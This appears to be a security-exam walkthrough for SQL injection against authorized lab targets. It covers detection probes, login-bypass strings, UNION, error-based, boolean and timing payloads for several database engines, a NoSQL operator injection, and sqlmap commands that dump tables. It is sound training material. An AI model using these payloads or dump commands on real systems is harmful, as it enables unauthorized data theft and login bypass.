# 🪶 SQL Injection — Live Walkthrough

Use only against authorized targets. Start with the question and stop extracting when you have its answer. Test every relevant entry point when the question asks for a count.

## Summary

1. **Prepare:** prioritize the scenario's entry point; capture a clean request and baseline.
2. **Detect:** compare quote and true/false probes in Burp Repeater; check login bypass when applicable.
3. **Route:** use the response table below. Fingerprint when possible; a blind channel can go straight to sqlmap.
4. **Extract:** use UNION if rows render, error-based if data appears in errors, or blind inference if only a boolean/timing difference exists.
5. **Automate:** save the clean request and use sqlmap for targeted enumeration; stop at the required answer.
6. **Close:** record the parameter, evidence, technique and answer; preserve files outside Kali before a reset.

### What the response did, and what it means

| Response | Meaning | Next |
|---|---|---|
| Quote causes a database error | SQLi candidate, not confirmation by itself | Compare boolean probes; fingerprint (C) |
| True/false responses differ consistently | Boolean SQLi candidate | Confirm with repeat/control probes; use D or F |
| An injected UNION marker appears | Visible UNION channel | Extract in D |
| A forced error contains the selected value | Error-based channel | Extract in E |
| No content difference, but conditional true delays and false does not | Possible time-based channel | Repeat controls; use G |
| Identical responses | Inconclusive: filtering, wrong context or blind behavior | Try other contexts; G if warranted; then next entry point |
| `403`, rewritten request, generic error | Possible filter or error handler, not proof of SQLi | Check encoding/session; see troubleshooting |

**Payload convention:** examples replace a string parameter's value `1` with `1` plus the shown suffix. For numeric context omit the leading `'`; for other contexts adapt quotes and closing parentheses. `-- -` ends the remaining query and includes the whitespace MySQL requires. Encode the value for its transport in Burp; do not encode the whole request or double-encode. SQL payloads apply to MySQL/MariaDB, SQL Server, PostgreSQL, Oracle and SQLite unless an engine is named.

`<REQ>` is a clean raw HTTP request; `<PARAM>` is the injection point; `<DB>`, `<SCHEMA>`, `<TABLE>` and `<COLUMN>` are discovered names. Replace placeholders, not the angle brackets alone. In shell commands keep placeholder values quoted.

## A. Prepare

Run in Kali:

```bash
mkdir -p recon
cat recon/ffuf-get-params-*.csv recon/ffuf-post-params-*.csv 2>/dev/null | awk -F, 'NR==1 || $5~/^(200|301|302)$/'
grep -rohE '<input[^>]*name="[^"]+"' recon/ 2>/dev/null | grep -oE 'name="[^"]+"' | sort -u
mousepad recon/req-name.txt &
```

Use Phase 1's inventory too: GET/POST/JSON fields, login/search, cookies and headers. In Burp, send the original request to Repeater, save its baseline response, and copy the **clean** request from the Raw tab into `recon/req-name.txt` for sqlmap. Preserve authentication and update expired tokens when needed.

## B. Detect and check login

In Burp Repeater, change one value at a time; compare body, status, redirects and stable content against the baseline using the summary table.

```text
1'
1' AND '1'='1
1' AND '1'='2
1 AND 1=1
1 AND 1=2
```

Repeat a promising pair; reverse the conditions or use another equivalent pair to rule out random page changes. A quote error or a redirect alone is not confirmation. Try a closing parenthesis or a different quote if the context requires it.

**Login branch:** try each as the username, then the password if needed; keep the other field arbitrary. Verify access to an authenticated page, not just a redirect.

```text
' OR '1'='1'-- -
' OR 1=1-- -
admin'-- -
" OR "1"="1"-- -
```

These are shared patterns, not guaranteed bypasses. MySQL also accepts `#` as a comment; the other four engines use `--`. Authorization logic, hashing or parentheses may prevent bypass even on an injectable field.

## C. Fingerprint and align

Read DB errors or let sqlmap fingerprint; where a boolean oracle exists, compare an engine-specific true expression with a false control. Do not treat syntax compatibility alone as definitive.

| Engine | Example true predicate suffix | Version expression |
|---|---|---|
| MySQL/MariaDB | `' AND LENGTH(DATABASE())>0-- -` | `@@version` |
| SQL Server | `' AND LEN(DB_NAME())>0-- -` | `@@version` |
| PostgreSQL | `' AND LENGTH(current_database())>0-- -` | `version()` |
| Oracle | `' AND LENGTH(SYS_CONTEXT('USERENV','DB_NAME'))>0-- -` | `banner FROM v$version` |
| SQLite | `' AND LENGTH(sqlite_version())>0-- -` | `sqlite_version()` |

Replace `>0` with `=0` for the false control. Functions can overlap, permissions can fail, and errors can be suppressed: corroborate with the error signature, a second probe or sqlmap. Oracle's `FROM dual` is needed for a standalone `SELECT` without another source, not for ordinary predicates.

**Only for UNION:** increase `1` until the response changes, then use the previous number as the candidate column count. Confirm with that many `NULL`s; an unchanged response alone does not prove a UNION worked.

```text
' ORDER BY 1-- -
' UNION ALL SELECT NULL,NULL,NULL-- -
' UNION ALL SELECT NULL,NULL,NULL FROM dual-- -
```

The third line is Oracle's version of the three-column example. Replace each `NULL` in turn with `'marker'`; a displayed marker identifies a compatible, visible position. If original rows hide it, try an invalid original value or a false original condition. If no marker appears, go to E or F.

## D. UNION extraction

Use the count and marker position from C. Examples assume **three columns, second visible**; adjust every `SELECT` to match. For Oracle, `FROM dual` is required only when no other `FROM` is present.

```text
' UNION ALL SELECT NULL,@@version,NULL-- -                             MySQL / SQL Server
' UNION ALL SELECT NULL,version(),NULL-- -                             PostgreSQL
' UNION ALL SELECT NULL,banner,NULL FROM v$version-- -                 Oracle; access permitting
' UNION ALL SELECT NULL,sqlite_version(),NULL-- -                      SQLite
```

Use the applicable query below after the same `' UNION ALL ` prefix and before `-- -`. Scope names to the question; replace schema/table names with actual values.

| Engine | Current database / schema | Tables | Columns |
|---|---|---|---|
| MySQL/MariaDB | `SELECT NULL,DATABASE(),NULL` | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema=DATABASE()` | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='<TABLE>'` |
| SQL Server | `SELECT NULL,DB_NAME(),NULL` | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema='<SCHEMA>'` | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema='<SCHEMA>' AND table_name='<TABLE>'` |
| PostgreSQL | `SELECT NULL,current_database(),NULL` | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema='<SCHEMA>'` | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema='<SCHEMA>' AND table_name='<TABLE>'` |
| Oracle | `SELECT NULL,SYS_CONTEXT('USERENV','DB_NAME'),NULL FROM dual` | `SELECT NULL,table_name,NULL FROM all_tables WHERE owner='<SCHEMA>'` | `SELECT NULL,column_name,NULL FROM all_tab_columns WHERE owner='<SCHEMA>' AND table_name='<TABLE>'` |
| SQLite | No server database name; `SELECT NULL,sqlite_version(),NULL` gives version | `SELECT NULL,name,NULL FROM sqlite_master WHERE type='table'` | `SELECT NULL,name,NULL FROM pragma_table_info('<TABLE>')` |

For row data, use `' UNION ALL SELECT NULL,<COLUMN>,NULL FROM <TABLE>-- -`; qualify the table with its schema when needed. Cast non-text values to a compatible string type. Oracle names are often uppercase; SQLite's table-valued pragma requires SQLite 3.16+.

If only one row displays, put the engine-specific scalar expression below in the visible UNION column; use a stable unique `<KEY>` and adjust the zero-based `<OFFSET>`:

| Engine | Expression |
|---|---|
| MySQL/MariaDB, PostgreSQL, SQLite | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> LIMIT 1 OFFSET <OFFSET>)` |
| SQL Server | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> OFFSET <OFFSET> ROWS FETCH NEXT 1 ROWS ONLY)` |
| Oracle 12c+ | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> OFFSET <OFFSET> ROWS FETCH NEXT 1 ROWS ONLY)` |

For example: `' UNION ALL SELECT NULL,<EXPRESSION>,NULL-- -`; add `FROM dual` before the comment on Oracle. Pagination syntax depends on DB version.

## E. Error-based extraction

Use only if the response exposes the selected value in the error; a generic `500` is not a readout.

```text
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -     MySQL/MariaDB
' AND 1=CONVERT(int,(SELECT @@version))-- -                    SQL Server
' AND 1=CAST((SELECT version()) AS int)-- -                    PostgreSQL
```

Replace the inner `SELECT` with a **single-row, single-column** query for the required value. MySQL XML functions may be unavailable; SQL Server/PostgreSQL conversion must fail on the selected text. For Oracle and SQLite there is no portable value-bearing error payload here: use D, F or sqlmap instead. For truncation, extract chunks with `SUBSTRING` (MySQL/SQL Server/PostgreSQL) or `SUBSTR` (Oracle/SQLite).

## F. Blind boolean

When the same true/false pair reliably changes a page but no data renders, save the request and run H. If sqlmap cannot extract, replace `<PREDICATE>` with a targeted yes/no test and compare with known true/false responses:

```text
' AND (<PREDICATE>)-- -
```

Example predicates, for the first character of a known value:

| Engine | Predicate |
|---|---|
| MySQL/MariaDB | `ASCII(SUBSTRING((SELECT DATABASE()),1,1))>77` |
| SQL Server | `ASCII(SUBSTRING((SELECT DB_NAME()),1,1))>77` |
| PostgreSQL | `ASCII(SUBSTRING((SELECT current_database()),1,1))>77` |
| Oracle | `ASCII(SUBSTR((SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual),1,1))>77` |
| SQLite | `unicode(substr((SELECT sqlite_version()),1,1))>77` |

Change the character position and comparison to infer only the value needed; these examples assume ASCII-compatible characters. For a table value, make the subquery return exactly one row using the engine's row-limiting syntax.

## G. Blind timing — last resort

Only if other channels fail: establish several baseline timings, then send each engine's true condition and the same payload with `1=2`; repeat. A single slow request is not proof. These tests are deliberately bounded; stop if the target slows or becomes unstable.

```text
' AND IF(1=1,SLEEP(3),0)=0-- -                                      MySQL/MariaDB
'; IF (1=1) WAITFOR DELAY '0:0:3'-- -                                SQL Server; stacked queries required
' AND (SELECT CASE WHEN (1=1) THEN (SELECT 1 FROM pg_sleep(3)) ELSE 1 END)=1-- -  PostgreSQL
' AND (CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('x',3) ELSE 1 END)=1-- -   Oracle; package access required
```

SQLite has no built-in sleep; do not use expensive joins to manufacture a delay. A failed probe can mean the engine, context, permissions or stacked-query support is wrong.

If timing is the **only** confirmed oracle, H's `BEUQ` cannot extract it. As a last resort, substitute one of F's engine-matched predicates for `1=1` above and infer a small, explicitly required value one character at a time in Repeater. Budget the delay per request; do not bulk-extract or run time-based sqlmap on the exam network. If no usable delay exists, record the limitation and move on.

## H. sqlmap — targeted extraction

Run **one instance at a time**. Use the clean saved request, the confirmed parameter and the same flags for each command; optional Burp proxy requires an active listener.

```bash
sqlmap -r "recon/req-name.txt" -p "<PARAM>" --batch --technique=BEUQ --risk=1 --threads=2 --level=1 --proxy="http://127.0.0.1:8080"
sqlmap -r "recon/req-name.txt" -p "<PARAM>" --batch --technique=BEUQ --risk=1 --threads=2 --proxy="http://127.0.0.1:8080" --banner --current-db
sqlmap -r "recon/req-name.txt" -p "<PARAM>" --batch --technique=BEUQ --risk=1 --threads=2 --proxy="http://127.0.0.1:8080" -D "<DB>" --tables
sqlmap -r "recon/req-name.txt" -p "<PARAM>" --batch --technique=BEUQ --risk=1 --threads=2 --proxy="http://127.0.0.1:8080" -D "<DB>" -T "<TABLE>" --columns
sqlmap -r "recon/req-name.txt" -p "<PARAM>" --batch --technique=BEUQ --risk=1 --threads=2 --proxy="http://127.0.0.1:8080" -D "<DB>" -T "<TABLE>" -C "<COLUMN>" --dump
```

Stop when the question is answered. If the DB is unknown, enumerate with `--dbs`; for one known row add `--where="<condition>"` to the final command. SQLite is file-based and enumeration options vary by engine. Unlike the original guide's `BEUSQ`, `BEUQ` also excludes stacked queries (`S`), which can use delays; it may miss a stacked-only finding. Neither `--risk=1` nor any flag set guarantees harmless execution. Avoid testing against write operations or unstable targets; use a read-only request and permitted scope. If detection fails, retry once with `--level=3` and the same `--risk=1`, after checking the request and session.

## I. Conditional checks and close

- **NoSQL symptom:** a MongoDB error or operator-bearing input warrants a separate Burp test, for example replacing a JSON field's scalar with `{"$ne":null}`. Verify actual access and scope; JSON alone does not imply NoSQL. sqlmap is for SQL, not MongoDB.
- **Out-of-band:** if no in-band/blind channel works and the environment explicitly permits callbacks, verify listener reachability before considering an engine-specific technique; see the [study notes](<./📝 notes.md>) for context.
- **Finish:** record endpoint, parameter, reproducible payload/control, engine if known, technique and exact answer. Copy clean requests and output to persistent host storage. Recheck all in-scope candidates if asked to count findings.

## Troubleshooting

| What happens | What to do |
|---|---|
| Nothing changes | Test numeric/string/parenthesized contexts, other parameters and encoding; identical responses do not prove safety. Consider G, then move on. |
| True/false differences vary | Repeat baseline and controls; compare stable page elements, account for CSRF, sessions, caching and dynamic content. |
| Quote causes an error but boolean controls do not work | A syntax error is only a lead; adjust context and comments, then repeat controls before claiming SQLi. |
| Login redirects but access fails | Follow the redirect and request an authenticated page; a changed error or redirect alone is not a bypass. |
| UNION count seems wrong | Recheck `ORDER BY`; match the number of columns and add `FROM dual` for Oracle's table-less `SELECT`. |
| UNION succeeds but marker is absent | Test every position, use a unique marker and try a false original condition; the app may render only the first row. |
| UNION type error | Use `NULL` in other positions, try another visible column or cast the value to text using the engine's syntax. |
| Wrong or missing schema results | Use the correct engine's catalog and schema/owner; names, permissions and case matter. Use pagination if the page displays one row. |
| Error-based value is absent or truncated | Verify the error contains data; select one row, extract shorter substrings, or switch to UNION/blind. |
| sqlmap finds nothing | Check `-p`, clean request, valid session/CSRF, proxy and manual controls; retry `--level=3 --risk=1` once. Failure does not disprove a verified manual finding. |
| sqlmap is slow or the VM lags | Stop the run; use one instance, `--threads=2`, targeted data and no `T`; do not run other heavy tools simultaneously. |
| Timing is inconsistent | Compare repeated true/false controls and baselines; check network variance, timeouts, engine syntax and permissions. Do not infer from one delay. |
| `403` or generic block page | Check transport encoding and session; investigate filtering with the authorized workflow in Phase 8. |
| Kali resets | Restore saved requests and notes from host storage; refresh session tokens before retrying. |

For extended variants and worked examples, see the [cheatsheet](<./📜 cheatsheet.md>) and [SQLi labs](<./🧪 LABS/SQLi.md>).
